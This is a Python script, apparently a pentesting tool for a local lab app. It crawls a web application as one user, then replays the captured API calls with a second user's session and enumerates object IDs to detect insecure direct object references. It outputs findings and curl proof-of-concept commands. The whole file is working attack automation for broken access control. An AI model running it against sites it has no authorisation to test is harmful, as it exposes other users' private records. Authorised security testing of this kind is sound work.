#!/usr/bin/env python3
"""
Autonomous IDOR hunter — pipeline:
  1. CRAWL   : Playwright logs in as user A (victim), clicks every button/link,
               captures all API requests + responses.
  2. CATALOG : dedup requests by (method, normalized URL).
  3. EXTRACT : find object references (numeric / UUID path segments, *_id params).
  4. REPLAY  : differential test with user B (attacker) session —
               swap auth, enumerate IDs, method probe.
  5. DIFF    : deterministic response comparison -> flag foreign data.
  6. REPORT  : findings table + PoC.

Usage:
  python lab_app.py                      # terminal 1
  python hunter.py --target http://localhost:5050 \
      --user-a wiener:peter --user-b carlos:hunter2
"""

import argparse
import json
import re
import time
from dataclasses import dataclass, field
from urllib.parse import urlparse, urljoin

import requests
from playwright.sync_api import sync_playwright

STATIC_EXT = (".js", ".css", ".png", ".jpg", ".svg", ".ico", ".woff", ".woff2", ".map")
SKIP_LINKS = re.compile(r"logout|signout|delete|remove|deactivate", re.I)
UUID_RE = re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}", re.I)
NUM_RE = re.compile(r"^\d+$")


@dataclass
class Record:
    method: str
    url: str
    status: int
    body: str
    signature: str = ""
    post_data: str = ""

    @property
    def path(self):
        return urlparse(self.url).path


def normalize(path: str) -> str:
    parts = []
    for seg in path.split("/"):
        if NUM_RE.match(seg):
            parts.append("{N}")
        elif UUID_RE.match(seg):
            parts.append("{UUID}")
        else:
            parts.append(seg)
    return "/".join(parts)


def signature(method: str, url: str) -> str:
    return f"{method} {normalize(urlparse(url).path)}"


# ---------- Phase 1: Playwright crawler ----------

def login_and_crawl(target: str, username: str, password: str, max_clicks: int = 40):
    """Login via web form, click every interactive element, capture API traffic."""
    captured: dict[str, Record] = {}

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        context = browser.new_context()
        page = context.new_page()

        def on_response(resp):
            try:
                req = resp.request
                u = urlparse(resp.url)
                if u.path.endswith(STATIC_EXT):
                    return
                if req.resource_type not in ("xhr", "fetch") and "/api/" not in u.path:
                    return
                body = ""
                try:
                    body = resp.body().decode("utf-8", errors="replace")[:4000]
                except Exception:
                    pass
                rec = Record(req.method, resp.url, resp.status, body)
                captured.setdefault(rec.signature or signature(rec.method, rec.url), rec)
            except Exception:
                pass

        page.on("response", on_response)

        # login
        page.goto(target, wait_until="networkidle")
        page.fill('input[name="username"]', username)
        page.fill('input[name="password"]', password)
        page.click('button[type="submit"], input[type="submit"], button:has-text("Sign in")')
        page.wait_for_load_state("networkidle")

        # BFS click-loop
        visited_pages, clicks = set(), 0
        queue = [page.url]
        while queue and clicks < max_clicks:
            url = queue.pop(0)
            if url in visited_pages or SKIP_LINKS.search(url):
                continue
            visited_pages.add(url)
            try:
                page.goto(url, wait_until="networkidle")
            except Exception:
                continue

            # collect same-origin links
            for a in page.query_selector_all("a[href]"):
                href = a.get_attribute("href") or ""
                full = urljoin(target, href)
                if full.startswith(target) and not SKIP_LINKS.search(full) and full not in visited_pages:
                    queue.append(full)

            # click buttons (same-page actions)
            buttons = page.query_selector_all("button")
            for btn in buttons:
                if clicks >= max_clicks:
                    break
                label = (btn.inner_text() or "").strip()
                if not label or SKIP_LINKS.search(label):
                    continue
                try:
                    before = page.url
                    btn.click(timeout=1500)
                    page.wait_for_timeout(400)
                    clicks += 1
                    if page.url != before and not page.url.startswith(target):
                        page.goto(before, wait_until="networkidle")
                except Exception:
                    continue

        cookies = {c["name"]: c["value"] for c in context.cookies()}
        browser.close()

    return list(captured.values()), cookies


# ---------- Phase 2-3: object-reference extraction ----------

def id_positions(path: str) -> list[int]:
    """Indices of path segments that look like object references."""
    segs = path.split("/")
    return [i for i, s in enumerate(segs) if NUM_RE.match(s) or UUID_RE.match(s)]


def mutate_path(path: str, seg_idx: int, new_id) -> str:
    segs = path.split("/")
    segs[seg_idx] = str(new_id)
    return "/".join(segs)


# ---------- Phase 4-5: differential replay + diff ----------

def owner_of(body: str) -> str | None:
    """Extract a user-identity marker from a JSON body, if present."""
    try:
        d = json.loads(body)
        for k in ("owner", "username", "user", "email"):
            if k in d:
                return str(d[k])
    except Exception:
        pass
    return None


def foreign(body: str, attacker: str) -> bool:
    """Body looks like it belongs to someone other than the attacker."""
    o = owner_of(body)
    if o:
        return o != attacker and attacker not in o
    # fallback: victim-looking PII in body that isn't attacker's
    return False


def replay(target: str, catalog: list[Record], cookies_b: dict, attacker: str):
    findings = []
    s = requests.Session()
    s.cookies.update(cookies_b)

    for rec in catalog:
        if rec.method != "GET":
            continue
        path = rec.path
        idxs = id_positions(path)
        if not idxs:
            continue

        for i in idxs:
            orig_id = path.split("/")[i]
            base = int(orig_id) if NUM_RE.match(orig_id) else 0
            candidates = {base - 1, base + 1}
            candidates.update(range(1, 8))        # small sequential sweep
            candidates.update(range(100, 107))    # offset range for invoice-style ids
            candidates.discard(base)

            for cid in sorted(candidates):
                murl = target.rstrip("/") + mutate_path(path, i, cid)
                try:
                    r = s.get(murl, timeout=5)
                except Exception:
                    continue

                if r.status_code == 200 and foreign(r.text, attacker):
                    cookie_hdr = "; ".join(f"{k}={v}" for k, v in cookies_b.items())
                    findings.append({
                        "severity": "HIGH",
                        "type": "IDOR",
                        "endpoint": signature("GET", murl).replace("{N}", str(cid)),
                        "evidence": f"user '{attacker}' read object {cid} owned by '{owner_of(r.text)}'",
                        "poc": f"curl -b '{cookie_hdr}' '{murl}'",
                        "snippet": r.text[:200],
                    })
                    break  # one confirmed ID per endpoint signature is enough
                elif r.status_code in (401, 403):
                    pass  # properly protected on this id
    return findings


def check_negative_controls(target: str, catalog: list[Record], cookies_b: dict, victim: str, attacker: str):
    """Replay victim's own URLs with attacker auth — protected endpoints must 403."""
    s = requests.Session()
    s.cookies.update(cookies_b)
    protected, vulnerable = [], []
    for rec in catalog:
        if rec.method != "GET":
            continue
        try:
            r = s.get(rec.url, timeout=5)
        except Exception:
            continue
        if r.status_code in (401, 403):
            protected.append(rec.url)
        elif r.status_code == 200 and foreign(r.text, attacker):
            vulnerable.append((rec.url, r.text[:200]))
    return protected, vulnerable


# ---------- main ----------

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user-a", required=True, help="victim  user:pass")
    ap.add_argument("--user-b", required=True, help="attacker user:pass")
    args = ap.parse_args()

    va, pa = args.user_a.split(":", 1)
    vb, pb = args.user_b.split(":", 1)
    target = args.target.rstrip("/")

    print(f"[1] CRAWL  as victim '{va}' ...")
    catalog, cookies_a = login_and_crawl(target, va, pa)
    for rec in catalog:
        print(f"      captured: {rec.method} {rec.path}  -> {rec.status}")

    print(f"\n[2] CRAWL  as attacker '{vb}' (auth session + own catalog) ...")
    catalog_b, cookies_b = login_and_crawl(target, vb, pb)
    print(f"      attacker sees {len(catalog_b)} endpoints")

    print(f"\n[3] DIFFERENTIAL REPLAY — victim URLs with attacker auth ...")
    protected, vulnerable = check_negative_controls(target, catalog, cookies_b, va, vb)
    for u in protected:
        print(f"      PROTECTED  {u}")
    for u, snip in vulnerable:
        print(f"      VULNERABLE {u}  -> {snip[:80]}")

    print(f"\n[4] ID ENUMERATION on object-reference endpoints ...")
    findings = replay(target, catalog, cookies_b, vb)
    print()

    if findings:
        print(f"🚨 {len(findings)} IDOR finding(s):")
        for f in findings:
            print(f"   [{f['severity']}] {f['endpoint']}")
            print(f"        {f['evidence']}")
            print(f"        PoC: {f['poc']}")
    else:
        print("✅ No IDOR found.")

    with open("idor_report.json", "w") as fh:
        json.dump({"target": target, "attacker": vb,
                   "catalog": [r.__dict__ for r in catalog],
                   "findings": findings}, fh, indent=2)
    print("\nReport written to idor_report.json")


if __name__ == "__main__":
    main()
